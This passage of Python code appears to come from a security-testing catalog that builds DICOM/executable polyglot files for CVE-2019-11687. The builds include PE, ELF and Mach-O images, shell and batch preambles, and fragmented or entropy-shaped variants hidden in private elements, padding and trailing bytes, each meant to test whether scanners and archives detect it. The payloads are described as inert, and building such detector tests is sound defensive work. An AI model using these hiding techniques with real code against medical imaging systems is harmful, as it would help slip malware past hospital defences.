        headers_value_start = (head + len(identity) + len(creator) + long_form)
        pad = -headers_value_start % 4          # 4-align the PE signature
        pe_offset = headers_value_start + pad
        headers_len = pe_headers_len(bits, sections=2)
        size_of_headers = align_up(pe_offset + headers_len, FILE_ALIGNMENT)
        headers_value_len = pad + headers_len
        headers_value_len += headers_value_len % 2   # OB values are even-length
        after_headers = headers_value_start + headers_value_len

        # Fragment 2 — section .vend, in the padding tail of a second private
        # element whose declared length covers it.
        content = b'VENDORCFG\x00'
        vend_value_start = after_headers + long_form
        vend_offset = align_up(
            max(vend_value_start + len(content), size_of_headers),
            FILE_ALIGNMENT)
        gap = vend_offset - (vend_value_start + len(content))
        after_vend = vend_offset + section_size

        # Fragment 3 — section .tail, past the end of the Data Set.
        end_of_dataset = after_vend + len(patient)
        tail_offset = align_up(end_of_dataset, FILE_ALIGNMENT)
        trailing_gap = tail_offset - end_of_dataset

        headers, (vend, tail) = pe_fragments(
            pe_offset,
            [(vend_offset, section_size), (tail_offset, section_size)],
            bits=bits, names=[b'.vend', b'.tail'])

        carriers = (
            Element(0x0009, 0x1001, 'OB', b'\x00' * pad + headers),
            Element(0x0009, 0x1002, 'UN', content + b'\x00' * gap + vend),
        )
        payload = CVEAttacks._polyglot_part10(
            preamble=dos_header(pe_offset) + dos_stub(
                b'C-SCARE: no PE section fits here (FileAlignment)'),
            insert=creator + b''.join(
                c.encode(implicit_vr=False, little_endian=True)
                for c in carriers),
            trailing=b'\x00' * trailing_gap + tail,
        )

        fragments = [
            {'zone': 'preamble_dos_header', 'offset': 0, 'length': 64,
             'part': 'DOS header'},
            {'zone': 'private_element', 'offset': pe_offset,
             'length': headers_len, 'part': 'PE headers and section table'},
            {'zone': 'element_padding', 'offset': vend_offset,
             'length': len(vend), 'part': "section '.vend' raw data"},
            {'zone': 'trailing', 'offset': tail_offset, 'length': len(tail),
             'part': "section '.tail' raw data"},
        ]
        for fragment in fragments:
            end = fragment['offset'] + fragment['length']
            assert end <= len(payload), (fragment, len(payload))
        return payload, fragments

    @staticmethod
    def _pedicom_published_tag(bits: int = 64) -> bytes:
        """PEDICOM with the carrier at (0009,0000), as the paper describes it.

        Aguilar & Palmer §5.2 report the reference implementation using
        "group 0x0009, element 0x0000, with a 12-byte Explicit VR (long form)
        header". That is the Group Length tag, which PS3.5 does not permit to
        hold an OB value, and there is no Private Creator claiming a block —
        Hetzel et al. §3.2 note a vendor "must first define a Private Creator
        Data Element to reserve a range of Data Element Numbers".

        Every other payload here uses the conformant form, because a validator
        can reject the published shape for a reason unrelated to what it
        hides. This one reproduces the published shape anyway: it is what the
        released toolkit emits, so a detector tuned only against a proper
        private block would miss the tool actually in circulation. pydicom
        reads it, which is the point — non-conformant is not the same as
        unparseable.
        """
        head = CVEAttacks._polyglot_head_len()
        identity = CVEAttacks._polyglot_identity()
        value_start = (head + len(identity) +
                       CVEAttacks._LONG_FORM_HEADER_LEN)
        pad = -value_start % 4
        pe_offset = value_start + pad

        carrier = Element(0x0009, 0x0000, 'OB',
                          b'\x00' * pad + pe_image(pe_offset, bits=bits))
        return CVEAttacks._polyglot_part10(
            preamble=dos_header(pe_offset) + dos_stub(),
            insert=carrier.encode(implicit_vr=False, little_endian=True),
        )

    @staticmethod
    def _fragmented_elfdicom(bits: int = 64
                             ) -> Tuple[bytes, List[Dict[str, Any]]]:
        """An ELF split across four regions, one of which no PE can use.

        The PE fragmentation payload had to leave the preamble's DOS-stub zone
        empty: a PE section must start on a 512-byte ``FileAlignment``
        boundary at or past ``SizeOfHeaders``, and bytes 0x40-0x7F satisfy
        neither. ELF has no such rule — a ``PT_LOAD`` may begin at any file
        offset provided ``p_vaddr`` agrees with it modulo the page size — so
        the same 64 bytes hold a real segment here.

        That is the concrete reason a scanner cannot reuse its PE reasoning:
        the regions worth searching are not the same regions, and the ELF set
        is strictly larger.

        Layout: header at 0, one segment in the preamble tail, the program
        header table in a private element, a second segment in an element's
        padding tail, and a third past the end of the Data Set.
        """
        head = CVEAttacks._polyglot_head_len()
        identity = CVEAttacks._polyglot_identity()
        patient = CVEAttacks._polyglot_patient()
        creator = CVEAttacks._POLYGLOT_PRIVATE_CREATOR.encode(
            implicit_vr=False, little_endian=True)
        long_form = CVEAttacks._LONG_FORM_HEADER_LEN
        phdr_len = ELF_PHDR_LEN[bits]
        header_len = ELF_HEADER_LEN[bits]

        # Segment A: the preamble bytes the ELF header does not occupy.
        stub_offset = header_len
        stub_size = PART10_PREAMBLE_LEN - header_len

        # The program header table, in a private OB element.
        table_value_start = (head + len(identity) + len(creator) + long_form)
        pad = -table_value_start % 8      # natural alignment of the phdr fields
        table_offset = table_value_start + pad
        table_len = 3 * phdr_len
        table_value_len = pad + table_len
        table_value_len += table_value_len % 2
        after_table = table_value_start + table_value_len

        # Segment B: the padding tail of a second private element. No
        # alignment maths — ELF takes the offset as it falls.
        content = b'VENDORCFG\x00'
        b_value_start = after_table + long_form
        seg_b_offset = b_value_start + len(content)
        seg_b_size = 0x100
        after_b = b_value_start + len(content) + seg_b_size

        # Segment C: past the final Data Element.
        seg_c_offset = after_b + len(patient)
        seg_c_size = 0x100

        table, (seg_a, seg_b, seg_c) = elf_fragments(
            table_offset,
            [(stub_offset, stub_size), (seg_b_offset, seg_b_size),
             (seg_c_offset, seg_c_size)],
            bits=bits)

        carriers = (
            Element(0x0009, 0x1001, 'OB', b'\x00' * pad + table),
            Element(0x0009, 0x1002, 'UN', content + seg_b),
        )
        payload = CVEAttacks._polyglot_part10(
            preamble=elf_header(table_offset, ph_count=3, bits=bits) + seg_a,
            insert=creator + b''.join(
                c.encode(implicit_vr=False, little_endian=True)
                for c in carriers),
            trailing=seg_c,
        )

        fragments = [
            {'zone': 'preamble_dos_stub', 'offset': stub_offset,
             'length': stub_size,
             'part': 'PT_LOAD 0 — a region no PE section can occupy'},
            {'zone': 'private_element', 'offset': table_offset,
             'length': table_len, 'part': 'program header table'},
            {'zone': 'element_padding', 'offset': seg_b_offset,
             'length': seg_b_size, 'part': 'PT_LOAD 1'},
            {'zone': 'trailing', 'offset': seg_c_offset,
             'length': seg_c_size, 'part': 'PT_LOAD 2'},
        ]
        for fragment in fragments:
            end = fragment['offset'] + fragment['length']
            assert end <= len(payload), (fragment, len(payload))
        return payload, fragments

    @staticmethod
    def _elfdicom_on_carrier(bits: int = 64, fill: str = 'strings',
                             segment_size: int = 0x400,
                             elf_type: int = ELF_TYPE_EXEC
                             ) -> Tuple[bytes, Dict[str, Any]]:
        """ELFDICOM embedded in a complete Secondary Capture image.

        The Linux counterpart of :meth:`_pedicom_on_carrier`, and the payload
        to reach for against a Linux PACS: an object the archive accepts on
        IOD grounds, which a ``file(1)``/``binfmt_elf`` magic check also calls
        an ELF executable. Only the preamble is replaced — the ELF header
        fits the first 64 bytes exactly — so the image still renders.
        """
        host = secondary_capture_carrier()
        before = inspect_carrier(host)
        data, offset = embed_in_carrier(
            host,
            lambda at: elf_image(at, bits=bits, segment_size=segment_size,
                                 fill=fill),
            align=8,
            preamble=lambda at: elf_header(
                at, ph_count=1, bits=bits, elf_type=elf_type).ljust(
                    PART10_PREAMBLE_LEN, b'\x00'),
        )
        after = inspect_carrier(data)
        return data, {
            'ph_offset': offset,
            'elf_bits': bits,
            'elf_type': 'ET_DYN' if elf_type == ELF_TYPE_DYN else 'ET_EXEC',
            'carrier_sop_instance_uid': after.sop_instance_uid,
            'study_instance_uid': after.study_instance_uid,
            'series_instance_uid': after.series_instance_uid,
            'carrier_pixel_data_offset': after.pixel_data_offset,
            'carrier_pixel_data_bytes': after.pixel_data_length,
            'carrier_pixel_data_intact':
                before.pixel_data_length == after.pixel_data_length,
        }

    @staticmethod
    def _elfdicom(bits: int = 64, segment_size: int = 0x200) -> bytes:
        """The ELF counterpart of :meth:`_pedicom`, with ELF's own rules.

        The 64-byte ``Elf64_Ehdr`` fits the first half of the preamble exactly,
        and ``e_phoff`` points past ``DICM`` at a program header table and its
        ``PT_LOAD`` segment in a private ``OB`` element. That is as far as the
        analogy with PE goes:

        * the ELF header itself cannot move — there is no ``e_lfanew``
          equivalent, so offset 0 is the only place a reader looks for it;
        * ``PT_LOAD`` wants ``p_offset`` congruent to ``p_vaddr`` modulo the
          page size, not aligned to a boundary, so the payload picks a virtual
          address to fit whatever offset the DICOM layout produced instead of
          padding to reach one;
        * ``e_phoff`` is padded only to 8, the natural alignment of the
          ``Elf64_Phdr`` fields a reader will cast over it.

        The image is structurally valid and deliberately not loadable: no
        ``PT_INTERP``, no ``PT_LOAD`` covering the headers, entry point 0.
        """
        creator = CVEAttacks._POLYGLOT_PRIVATE_CREATOR.encode(
            implicit_vr=False, little_endian=True)
        head = CVEAttacks._polyglot_head_len()
        identity = CVEAttacks._polyglot_identity()
        value_start = (head + len(identity) + len(creator) +
                       CVEAttacks._LONG_FORM_HEADER_LEN)
        pad = -value_start % 8
        ph_offset = value_start + pad

        image = elf_image(ph_offset, bits=bits, segment_size=segment_size)
        carrier = Element(0x0009, 0x1001, 'OB', b'\x00' * pad + image)
        return CVEAttacks._polyglot_part10(
            preamble=elf_header(ph_offset, ph_count=1, bits=bits).ljust(
                128, b'\x00'),
            insert=creator + carrier.encode(implicit_vr=False,
                                            little_endian=True),
        )

    @staticmethod
    def _machodicom(arch: str = 'arm64', segment_size: int = 0x200) -> bytes:
        """The Mach-O counterpart of :meth:`_pedicom`, which relocates least.

        ``mach_header_64`` and its load commands must be contiguous, so both
        live in the preamble — 104 bytes of the 128 available, and a second
        ``LC_SEGMENT_64`` or a single ``section_64`` would not fit. Only the
        segment *contents* move out to a private ``OB`` element, addressed by
        ``fileoff``.

        The payload therefore tests one thing honestly: whether a scanner's
        magic table and load-command walk reach an embedded Mach-O. It does
        not test loadability — arm64 macOS requires a valid code signature
        before ``execve`` will touch an image, and that cannot be synthesised
        inertly.
        """
        creator = CVEAttacks._POLYGLOT_PRIVATE_CREATOR.encode(
            implicit_vr=False, little_endian=True)
        head = CVEAttacks._polyglot_head_len()
        identity = CVEAttacks._polyglot_identity()
        value_start = (head + len(identity) + len(creator) +
                       CVEAttacks._LONG_FORM_HEADER_LEN)
        pad = -value_start % 8
        segment_offset = value_start + pad

        carrier = Element(0x0009, 0x1001, 'OB',
                          b'\x00' * pad + macho_image(segment_size))
        return CVEAttacks._polyglot_part10(
            preamble=macho_header(segment_offset, segment_size,
                                  arch=arch).ljust(128, b'\x00'),
            insert=creator + carrier.encode(implicit_vr=False,
                                            little_endian=True),
        )

    # -- Embedding into a real, storable image object ----------------------
    #
    # The payloads above build their own minimal Part-10 file, which proves
    # the structure and stops there: a Secondary Capture with no Pixel Data,
    # no Study or Series UID and no image geometry is an incomplete object,
    # and an archive rejects it against the IOD before any private element is
    # read. These carry the same constructions on an object a PACS has no
    # reason to refuse, so a rejection means something.

    @staticmethod
    def _pedicom_on_carrier(bits: int = 64, fill: str = 'zeros',
                            section_size: int = 0x200,
                            section_name: bytes = b'.rdata'
                            ) -> Tuple[bytes, Dict[str, Any]]:
        """PEDICOM embedded in a complete Secondary Capture image.

        The private element sorts between the (0008,xxxx) and (0010,xxxx)
        groups, so the PE lands well ahead of (7FE0,0010) and the image is
        untouched — the object still renders as the gradient a viewer would
        show. ``e_lfanew`` is resolved against the finished file, which is why
        the image is built by a callback that receives its own offset.
        """
        host = secondary_capture_carrier()
        before = inspect_carrier(host)
        data, offset = embed_in_carrier(
            host,
            lambda at: pe_image(at, bits=bits, section_size=section_size,
                                section_name=section_name, fill=fill),
            align=4,
            preamble=lambda at: dos_header(at) + dos_stub(),
        )
        after = inspect_carrier(data)
        return data, {
            'pe_offset': offset,
            'pe_bits': bits,
            'carrier_sop_class_uid': after.sop_class_uid,
            'carrier_sop_instance_uid': after.sop_instance_uid,
            'study_instance_uid': after.study_instance_uid,
            'series_instance_uid': after.series_instance_uid,
            'carrier_pixel_data_offset': after.pixel_data_offset,
            'carrier_pixel_data_bytes': after.pixel_data_length,
            'carrier_pixel_data_intact':
                before.pixel_data_length == after.pixel_data_length,
        }

    # The published example magic from the V3GAS talk's SLDPLD format. The
    # talk states the real string is generated per engagement, so a signature
    # on this literal catches only the demo — which is exactly what the pair
    # of payloads below is for.
    _SLDPLD_EXAMPLE_MAGIC = b'SLDPLD\x00\x00'
    _SLDPLD_ALTERNATE_MAGIC = b'CSCARE\x00\x00'

    @staticmethod
    def _tagged_blob(magic: bytes, body: bytes) -> bytes:
        """``[magic 8B][size uint32 LE][body]`` — the SLDPLD container shape.

        The framing is the durable signal. A loader that reads a length-
        prefixed blob out of a private element needs a magic to find it and a
        size to bound it, whatever bytes it later hands to something else, so
        a detector keyed on the *structure* keeps working when the magic
        changes and one keyed on the string does not.

        ``body`` here is an inert marker. Nothing in this catalog emits
        executable code, and a container carrying a marker exercises exactly
        the same recogniser.
        """
        if len(magic) != 8:
            raise ValueError(f'magic is {len(magic)} bytes, must be 8')
        return magic + struct.pack('<I', len(body)) + body

    @staticmethod
    def _sldpld_on_carrier(magic: bytes) -> Tuple[bytes, Dict[str, Any]]:
        """A length-prefixed private-tag container on a storable image.

        Placed the way the talk describes it — a private element after the
        File Meta group and ahead of the pixel data — so a viewer renders the
        image and a conforming parser walks past the container without
        inspecting it.
        """
        marker = (b'C-SCARE INERT MARKER: this container carries no code. '
                  b'It exists so a scanner can be tested against the '
                  b'framing, not against a payload.')
        body = CVEAttacks._tagged_blob(magic, marker)
        host = secondary_capture_carrier()
        before = inspect_carrier(host)
        data, offset = embed_in_carrier(host, lambda _at: body, align=2)
        after = inspect_carrier(data)
        return data, {
            'container_offset': offset,
            'container_magic': magic.rstrip(b'\x00').decode('ascii'),
            'carrier_sop_instance_uid': after.sop_instance_uid,
            'study_instance_uid': after.study_instance_uid,
            'series_instance_uid': after.series_instance_uid,
            'container_body_bytes': len(marker),
            'carrier_pixel_data_offset': after.pixel_data_offset,
            'carrier_pixel_data_intact':
                before.pixel_data_length == after.pixel_data_length,
        }

    @staticmethod
    def cve_2019_11687_polyglot() -> List[AttackResult]:
        """
        CVE-2019-11687: Executable Embedding in DICOM Preamble

        The 128-byte preamble can contain PE/ELF headers, making the file
        valid as both DICOM and executable.

        Payloads split along four axes.

        *Which second format* the file also claims to be — PE, ELF, Mach-O,
        shell, batch, TIFF — decides whether a scanner's magic-byte table fires
        at all. The three executable formats are built to their own rules
        rather than by transposing the PE construction, because they do not
        relocate the same things: see :meth:`_elfdicom` and
        :meth:`_machodicom`.

        *Which safe zone* carries the foreign bytes decides whether the scanner
        ever reads them: the preamble is in front of every reader, while a
        private element, an element's padding tail, and the space past the
        final element are all regions a conforming parser walks over without
        inspecting. ``metadata['zone']`` names the region under test.

        *Whether the payload is contiguous* decides whether a signature written
        over a whole image can match it at all. ``zone='fragmented'`` marks the
        payload that is cut across three regions with Data Set structure in
        between; ``metadata['fragments']`` maps where each piece landed.

        *What the bytes look like statistically* decides whether an entropy or
        histogram triage step separates the file from a benign one before
        anything parses it. ``metadata['fill']`` names the content profile.
        """
        results = []

        # Test 1: the full PEDICOM cross-reference — MZ in the ignored
        # preamble, PE image in an opaque private element (PE32+, x86-64).
        results.append(AttackResult(
            name='cve_2019_11687_01_pe_header',
            category='cve',
            payload=CVEAttacks._pedicom(bits=64),
            description='DOS header in the preamble whose e_lfanew points at a '
                        'PE32+ image in a private OB element (PEDICOM)',
            expected_behavior='Scanner should detect the PE image behind the '
                              'preamble; PACS should not store an executable',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64}
        ))

        # Test 2: a complete Elf64_Ehdr in the preamble. It is exactly 64 bytes
        # and needs no relocation pointer, so unlike PE the whole ELF header
        # fits in the first half of the preamble with nothing left dangling.
        results.append(AttackResult(
            name='cve_2019_11687_02_elf_header',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                elf_header(ph_offset=0, ph_count=0).ljust(128, b'\x00')),
            description='Complete 64-byte Elf64_Ehdr in the DICOM preamble '
                        '(ELFDICOM)',
            expected_behavior='Scanner should detect ELF signature',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'preamble_dos_header', 'elf_bits': 64}
        ))

        # Test 3: Shell script in preamble.
        #
        # The `exit 0` is load-bearing. A shebang and a comment marker are not
        # enough: `#` comments to the end of its line only, so without an exit
        # the interpreter runs on into the Data Set and parses DICOM bytes as
        # shell. `sh -n` rejected the earlier version with "EOF in backquote
        # substitution" — it was a file that *looked* like a script polyglot
        # and was not one. Hetzel et al. Fig. 2 shows the same construction
        # with "a proper exit from the script" for this reason.
        script = b'#!/bin/sh\nexit 0\n#'
        script += b'\x00' * (128 - len(script))

        results.append(AttackResult(
            name='cve_2019_11687_03_script_preamble',
            category='cve',
            payload=CVEAttacks._polyglot_part10(script),
            description='POSIX shell script in the DICOM preamble that exits '
                        'before the Data Set',
            expected_behavior='Scanner should detect the shebang; a file that '
                              'is both a rendered image and a script the '
                              'shell will run is the point',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'shell',
                      'zone': 'preamble_dos_header'}
        ))

        # Test 4: Batch script in preamble. `EXIT /B` for the same reason
        # `exit 0` is there in test 3 — REM comments one line, and cmd.exe
        # would otherwise keep reading the Data Set as batch commands.
        batch = b'@echo off\r\nEXIT /B 0\r\nREM '
        batch += b' ' * (128 - len(batch))

        results.append(AttackResult(
            name='cve_2019_11687_04_batch_preamble',
            category='cve',
            payload=CVEAttacks._polyglot_part10(batch),
            description='Windows batch script in the DICOM preamble that '
                        'exits before the Data Set',
            expected_behavior='Scanner should detect batch content in the '
                              'preamble',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'batch',
                      'zone': 'preamble_dos_header'}
        ))

        # Test 5: a complete 1x1 TIFF inside the preamble.
        #
        # Whole-slide imaging really does ship TIFF/DICOM dual-purpose files,
        # so this one has to open as an image, not just carry the magic. The
        # earlier version declared an IFD with zero directory entries: `file`
        # reported "TIFF image data, direntries=0" while Pillow refused it
        # with UnidentifiedImageError, which made it a magic probe wearing a
        # dual-purpose label.
        #
        # Eight tags is the minimum a reader needs, and at 12 bytes each the
        # whole structure plus one pixel fits the 128-byte preamble with room
        # to spare.
        _tiff_ifd_offset = 8
        _tiff_entries = [
            (0x0100, 3, 1, 1),        # ImageWidth  = 1
            (0x0101, 3, 1, 1),        # ImageLength = 1
            (0x0102, 3, 1, 8),        # BitsPerSample = 8
            (0x0103, 3, 1, 1),        # Compression = none
            (0x0106, 3, 1, 1),        # PhotometricInterpretation = BlackIsZero
            (0x0111, 4, 1, 0),        # StripOffsets — patched below
            (0x0116, 3, 1, 1),        # RowsPerStrip = 1
            (0x0117, 4, 1, 1),        # StripByteCounts = 1
        ]
        _tiff_pixel_offset = (_tiff_ifd_offset + 2
                              + len(_tiff_entries) * 12 + 4)
        tiff = b'II*\x00' + struct.pack('<I', _tiff_ifd_offset)
        tiff += struct.pack('<H', len(_tiff_entries))
        for tag, field_type, count, value in _tiff_entries:
            if tag == 0x0111:
                value = _tiff_pixel_offset
            # Values <= 4 bytes live in the value field itself, left-aligned.
            tiff += struct.pack('<HHI', tag, field_type, count)
            tiff += (struct.pack('<H', value) + b'\x00\x00'
                     if field_type == 3 else struct.pack('<I', value))
        tiff += struct.pack('<I', 0)          # no next IFD
        tiff += b'\x80'                       # the single mid-grey pixel
        assert len(tiff) == _tiff_pixel_offset + 1, len(tiff)
        tiff = tiff.ljust(128, b'\x00')       # pad out the 128-byte preamble

        file_data = CVEAttacks._polyglot_part10(tiff)

        results.append(AttackResult(
            name='cve_2019_11687_05_tiff_header',
            category='cve',
            payload=file_data,
            description='TIFF header in DICOM preamble (dual-purpose TIFF/DICOM)',
            expected_behavior='Scanner should detect TIFF signature',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'TIFF',
                      'zone': 'preamble_dos_header'}
        ))

        # Test 6: Mach-O header plus its load commands in the preamble. The
        # published construction targets the Windows loader, but the preamble
        # is loader-agnostic — a scanner whose magic table stops at MZ and
        # \x7fELF misses this one entirely. Load commands have to sit
        # contiguously behind the header, so at 104 bytes this is very nearly
        # the largest Mach-O that fits a 128-byte preamble at all.
        results.append(AttackResult(
            name='cve_2019_11687_06_macho_header',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                macho_header(segment_offset=0, segment_size=0,
                             arch='arm64').ljust(128, b'\x00')),
            description='mach_header_64 and a complete LC_SEGMENT_64 in the '
                        'DICOM preamble',
            expected_behavior='Scanner should detect Mach-O signature',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'MachO',
                      'zone': 'preamble_dos_header', 'macho_arch': 'arm64'}
        ))

        # Test 7: the PE32 (x86) variant of test 1. The two Optional Header
        # layouts differ in width and field order, so a scanner that parses
        # PE32+ correctly can still walk off the end of a PE32 image.
        results.append(AttackResult(
            name='cve_2019_11687_07_pe32_private_element',
            category='cve',
            payload=CVEAttacks._pedicom(bits=32),
            description='PEDICOM with a PE32 (x86) image in a private OB element',
            expected_behavior='Scanner should detect the PE image behind the '
                              'preamble regardless of Optional Header layout',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 32}
        ))

        # Test 8: the DOS stub half of the preamble (bytes 0x40-0x7F). It is
        # never executed in protected mode and no DICOM reader looks at it, so
        # it is 64 bytes of storage that survives a round trip through a PACS
        # while belonging to neither format's parsed structure.
        stub_marker = b'C-SCARE-STUB-ZONE:' + bytes(range(0x20, 0x40))
        results.append(AttackResult(
            name='cve_2019_11687_08_dos_stub_zone',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                dos_header(e_lfanew=0) + stub_marker.ljust(64, b'\x00')),
            description='Marker payload in the preamble DOS stub (bytes '
                        '0x40-0x7F), a region neither format parses',
            expected_behavior='PACS should zero or reject a non-empty preamble '
                              'rather than round-trip 64 attacker bytes',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'preamble_dos_stub',
                      'marker': stub_marker.decode('latin-1')}
        ))

        # Test 9: the padding tail of a Data Element. Same reachability as the
        # private-element carrier, but stealthier against inventory-style
        # defences: no new tag appears, only an existing element whose declared
        # length runs past where its value stops.
        content = b'VENDORCFG\x00'
        creator = CVEAttacks._POLYGLOT_PRIVATE_CREATOR.encode(
            implicit_vr=False, little_endian=True)
        value_start = (CVEAttacks._polyglot_head_len() +
                       len(CVEAttacks._polyglot_identity()) + len(creator) +
                       CVEAttacks._LONG_FORM_HEADER_LEN)
        pad_start = value_start + len(content)
        pe_offset = pad_start + (-pad_start % 4)
        carrier = Element(
            0x0009, 0x1002, 'UN',
            content + b'\x00' * (pe_offset - pad_start) + pe_image(pe_offset))

        results.append(AttackResult(
            name='cve_2019_11687_09_element_padding_gap',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                preamble=dos_header(pe_offset) + b'\x00' * 64,
                insert=creator + carrier.encode(implicit_vr=False,
                                                little_endian=True)),
            description='PE image hidden in the padding tail of a Data Element '
                        'whose declared length covers it',
            expected_behavior='Scanner should inspect whole element values, not '
                              'just the content up to the first padding byte',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'element_padding', 'pe_bits': 64}
        ))

        # Test 10: everything past the final Data Element. A reader stops at
        # the end of the Data Set, so this region is invisible to DICOM
        # tooling — yet it is inside the file the PE loader maps.
        head_len = CVEAttacks._polyglot_head_len()
        trailing_offset = head_len + len(CVEAttacks._polyglot_body())
        results.append(AttackResult(
            name='cve_2019_11687_10_trailing_append',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                preamble=dos_header(trailing_offset) + b'\x00' * 64,
                trailing=pe_image(trailing_offset)),
            description='PE image appended after the final Data Element, '
                        'outside the Data Set entirely',
            expected_behavior='PACS should truncate or reject bytes past the '
                              'end of the Data Set',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'trailing', 'pe_bits': 64}
        ))

        # Test 11: one PE image cut across three zones. Tests 1 and 7-10 each
        # put a whole image in one region, which is what a contiguous-byte
        # signature is written against; this one splits it along its own
        # structural seams so no run of the file contains the image. The
        # loader still reassembles it, because PointerToRawData was never
        # required to point anywhere in particular.
        fragmented, fragments = CVEAttacks._fragmented_pedicom(bits=64)
        results.append(AttackResult(
            name='cve_2019_11687_11_fragmented_zones',
            category='cve',
            payload=fragmented,
            description='PE headers, section .vend and section .tail split '
                        'across a private element, an element padding tail '
                        'and the trailing region',
            expected_behavior='Scanner should follow the section table rather '
                              'than match a contiguous image; a signature over '
                              'a whole PE will not fire on this file',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'fragmented', 'pe_bits': 64,
                      'fragments': fragments}
        ))

        # Test 12: the ELF analogue of test 1. Not a transposition of the PE
        # construction — the ELF header cannot leave offset 0, and PT_LOAD
        # wants a congruence rather than an alignment, so the payload is built
        # to ELF's rules. See CVEAttacks._elfdicom.
        results.append(AttackResult(
            name='cve_2019_11687_12_elf_private_element',
            category='cve',
            payload=CVEAttacks._elfdicom(bits=64),
            description='ELFDICOM: Elf64_Ehdr in the preamble whose e_phoff '
                        'points at a program header table and PT_LOAD segment '
                        'in a private OB element',
            expected_behavior='Scanner should follow e_phoff past the '
                              'preamble; a magic-table match on \\x7fELF alone '
                              'stops at the first 4 bytes',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'private_element', 'elf_bits': 64}
        ))

        # Test 13: the Mach-O analogue, which relocates the least of the three.
        # Only segment contents leave the preamble; the header and load
        # commands cannot. That asymmetry is the point of shipping it.
        results.append(AttackResult(
            name='cve_2019_11687_13_macho_private_element',
            category='cve',
            payload=CVEAttacks._machodicom(arch='arm64'),
            description='Mach-O whose LC_SEGMENT_64 fileoff addresses segment '
                        'contents in a private OB element',
            expected_behavior='Scanner should walk load commands and follow '
                              'fileoff rather than stopping at the header',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'MachO',
                      'zone': 'private_element', 'macho_arch': 'arm64'}
        ))

        # Tests 14 and 15: the same construction as test 1 with its byte
        # statistics deliberately changed. A zero-filled section and a
        # zero-filled DOS stub are structurally correct and statistically
        # unmistakable — an entropy-scoring triage step separates them from
        # real images without parsing anything. These two bracket the range a
        # detector benchmark needs: ordinary read-only data, and the packed
        # profile a compressed payload would have.
        shaped = CVEAttacks._pedicom(
            bits=64, fill='strings', section_name=b'.rdata',
            section_size=0x400, stub=dos_stub())
        results.append(AttackResult(
            name='cve_2019_11687_14_low_entropy_profile',
            category='cve',
            payload=shaped,
            description="PEDICOM whose .rdata section carries string-table "
                        "content and whose DOS stub carries the usual message, "
                        "giving the file an ordinary entropy profile",
            expected_behavior='Detection should not depend on the payload '
                              'being zero-filled; this file has the histogram '
                              'of a benign image',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64,
                      'fill': 'strings',
                      'section_entropy': round(
                          shannon_entropy(filler('strings', 0x400)), 3)}
        ))

        results.append(AttackResult(
            name='cve_2019_11687_15_high_entropy_profile',
            category='cve',
            payload=CVEAttacks._pedicom(
                bits=64, fill='packed', section_name=b'.rsrc',
                section_size=0x1000, stub=dos_stub()),
            description='PEDICOM whose .rsrc section carries high-entropy '
                        'content, the profile of a packed or encrypted '
                        'payload',
            expected_behavior='An entropy-scoring triage step should rank this '
                              'file above the string-filled variant; both are '
                              'the same construction',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64,
                      'fill': 'packed',
                      'section_entropy': round(
                          shannon_entropy(filler('packed', 0x1000)), 3)}
        ))

        # Test 16: the same construction as test 1, carried by an object an
        # archive has no reason to refuse. Tests 1-15 build their own minimal
        # Part-10 file, which proves the structure and stops there — a
        # Secondary Capture with no Pixel Data and no Study/Series UID is an
        # incomplete object, so a PACS rejects it against the IOD and the
        # private element is never read. Here the payload rides a complete
        # image that still renders, so a rejection is about the executable.
        carried, carried_meta = CVEAttacks._pedicom_on_carrier(
            bits=64, fill='strings', section_name=b'.rdata')
        results.append(AttackResult(
            name='cve_2019_11687_16_pe_in_storable_image',
            category='cve',
            payload=carried,
            description='PEDICOM embedded in a complete Secondary Capture '
                        'object that still renders its image',
            expected_behavior='PACS should reject or strip the executable; a '
                              'rejection here is about the payload, not about '
                              'an incomplete object',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element',
                      'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                      'sop_instance_uid': carried_meta[
                          'carrier_sop_instance_uid'],
                      'carrier': 'secondary_capture_image',
                      **carried_meta}
        ))

        # Tests 17 and 18: the length-prefixed private-tag container the V3GAS
        # talk calls SLDPLD — a magic, a 32-bit size, and a body a loader
        # would read back out. The body here is an inert marker; the framing
        # is what a scanner has to recognise.
        #
        # Two magics on purpose. The talk states the real string is generated
        # per engagement, so a detector keyed on the published literal catches
        # 17 and misses 18, while one keyed on the structure catches both.
        # Shipping only the published magic would score the weaker detector as
        # a pass.
        for suffix, name, magic in (
                ('17', 'published_magic', CVEAttacks._SLDPLD_EXAMPLE_MAGIC),
                ('18', 'rotated_magic', CVEAttacks._SLDPLD_ALTERNATE_MAGIC)):
            payload, container_meta = CVEAttacks._sldpld_on_carrier(magic)
            results.append(AttackResult(
                name=f'cve_2019_11687_{suffix}_private_tag_container_{name}',
                category='cve',
                payload=payload,
                description='Length-prefixed container (magic + uint32 size + '
                            f'body) in a private OB element, magic '
                            f'{container_meta["container_magic"]!r}',
                expected_behavior='Scanner should key on the container framing '
                                  'inside private elements, not on one literal '
                                  'magic string',
                metadata={'cve': 'CVE-2019-11687',
                          'zone': 'private_element',
